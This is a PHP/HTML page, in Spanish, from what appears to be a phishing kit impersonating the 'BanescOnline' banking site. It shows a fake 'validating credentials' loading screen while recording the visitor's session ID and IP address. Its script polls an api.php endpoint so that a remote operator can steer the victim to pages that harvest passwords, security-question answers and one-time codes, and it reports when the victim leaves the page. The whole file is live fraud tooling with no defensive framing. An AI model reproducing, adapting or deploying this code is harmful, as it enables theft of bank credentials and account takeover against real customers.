<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'ip' => obtenerIpCliente(),
        'estado' => 'En espera',
        'destino' => 'carga',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];
$s['ip'] = obtenerIpCliente();
$s['ultimo_latido'] = time();
$s['desconectado_pendiente_desde'] = null;
$s['estado_conexion'] = '🟢 Activo';

$pasoQuery = strtolower(trim((string)($_GET['paso'] ?? '')));
if ($pasoQuery !== '') {
    $s['paso_carga'] = $pasoQuery;
}

$pasoActual = strtolower((string)($s['paso_carga'] ?? 'usuario'));
if ($pasoActual === 'clave' || $pasoActual === 'credenciales' || $pasoActual === 'password') {
    $mensajeCarga = 'Validando credenciales... Por favor espere...';
} elseif ($pasoActual === 'preguntas' || $pasoActual === 'seguridad') {
    $mensajeCarga = 'Validando respuestas de seguridad... Por favor espere...';
} else {
    $mensajeCarga = 'Validando usuario... Por favor espere...';
}

guardarSesiones($sesiones);
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="utf-8"/>
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no"/>
  <title>BanescOnline — Validando información</title>
  <style>
    * { box-sizing: border-box; -webkit-tap-highlight-color: transparent; }
    html, body {
      margin: 0; padding: 0; width: 100%; height: 100%; min-height: 100vh;
      background-color: #ffffff; color: #3f4641;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
    }
    .pantalla-carga {
      position: relative; width: 100%; min-height: 100vh; background-color: #ffffff;
      display: flex; flex-direction: column; align-items: center; justify-content: center; padding: 24px;
    }
    .loader-bloque {
      display: flex; flex-direction: column; align-items: center; gap: 18px;
    }
    .aro-marca {
      position: relative; width: 76px; height: 76px;
      display: flex; align-items: center; justify-content: center;
    }
    .aro-giratorio {
      position: absolute; inset: 0; border-radius: 50%;
      border: 2px solid transparent; border-top-color: #9aa0a6; border-right-color: #dadce0;
      animation: girar 1.1s linear infinite;
    }
    .emblema-esferas {
      position: relative; width: 38px; height: 34px;
    }
    .esfera {
      position: absolute; border-radius: 50%;
    }
    .esfera-roja {
      width: 14px; height: 14px; background: #d62828; top: 11px; left: 12px; z-index: 3;
    }
    .esfera-azul {
      width: 11px; height: 11px; background: #1e3a8a; top: 15px; left: 4px; z-index: 2;
    }
    .esfera-verde {
      width: 11px; height: 11px; background: #2e7d32; top: 3px; left: 17px; z-index: 2;
    }
    .semiaro-rojo {
      position: absolute; width: 32px; height: 18px;
      border-bottom: 4px solid #d62828; border-left: 3px solid transparent; border-right: 3px solid transparent;
      border-radius: 0 0 20px 20px; bottom: 1px; left: 3px; z-index: 1;
    }
    .barra-verde {
      width: 240px; max-width: 78vw; height: 3px; background-color: #1b7a3d; border-radius: 2px;
    }
    .texto-estado {
      margin: 4px 0 0; text-align: center; font-size: 13px; line-height: 1.4;
      color: #4a4f4c; font-weight: 400;
    }
    @keyframes girar { to { transform: rotate(360deg); } }
  </style>
</head>
<body>
  <main class="pantalla-carga" aria-live="polite" aria-busy="true">
    <div class="loader-bloque">
      <div class="aro-marca" role="status" aria-label="Cargando">
        <div class="aro-giratorio"></div>
        <div class="emblema-esferas" aria-hidden="true">
          <span class="esfera esfera-verde"></span>
          <span class="esfera esfera-azul"></span>
          <span class="esfera esfera-roja"></span>
          <span class="semiaro-rojo"></span>
        </div>
      </div>
      <div class="barra-verde" aria-hidden="true"></div>
      <p id="texto-carga" class="texto-estado"><?php echo htmlspecialchars($mensajeCarga, ENT_QUOTES, 'UTF-8'); ?></p>
    </div>
  </main>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      const textoCargaEl = document.getElementById('texto-carga');
      const destinos = {
        'index': `index.php?sid=${encodeURIComponent(sid)}`,
        'index_err': `index.php?sid=${encodeURIComponent(sid)}&error=1`,
        'preguntas': `preguntas.php?sid=${encodeURIComponent(sid)}`,
        'preguntas_err': `preguntas.php?sid=${encodeURIComponent(sid)}&error=1`,
        'clave': `clave.php?sid=${encodeURIComponent(sid)}`,
        'clave_err': `clave.php?sid=${encodeURIComponent(sid)}&error=1`,
        'otp': `otp.php?sid=${encodeURIComponent(sid)}`
      };

      function aplicarTextoPorPaso(paso) {
        if (!textoCargaEl || !paso) return;
        const p = String(paso).toLowerCase();
        if (p === 'clave' || p === 'credenciales' || p === 'password') {
          textoCargaEl.textContent = 'Validando credenciales... Por favor espere...';
        } else if (p === 'preguntas' || p === 'seguridad') {
          textoCargaEl.textContent = 'Validando respuestas de seguridad... Por favor espere...';
        } else {
          textoCargaEl.textContent = 'Validando usuario... Por favor espere...';
        }
      }

      const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
      const consultarEstado = () => {
        fetch(`api.php?action=estado&sid=${encodeURIComponent(sid)}&t=${Date.now()}`, { cache: 'no-store' })
          .then(r => r.json())
          .then(data => {
            if (!data || !data.ok) return;
            if (data.paso_carga) {
              aplicarTextoPorPaso(data.paso_carga);
            }
            const dest = String(data.destino || 'carga');
            if (dest !== 'carga' && destinos[dest]) {
              window.location.replace(destinos[dest]);
            }
          })
          .catch(() => {});
      };

      latido();
      consultarEstado();
      setInterval(latido, 8000);
      setInterval(consultarEstado, 1500);

      const salida = () => {
        const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
        if (navigator.sendBeacon) navigator.sendBeacon(url, '');
        else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
      };
      document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
      window.addEventListener('pagehide', salida);
    })();
  </script>
</body>
</html>
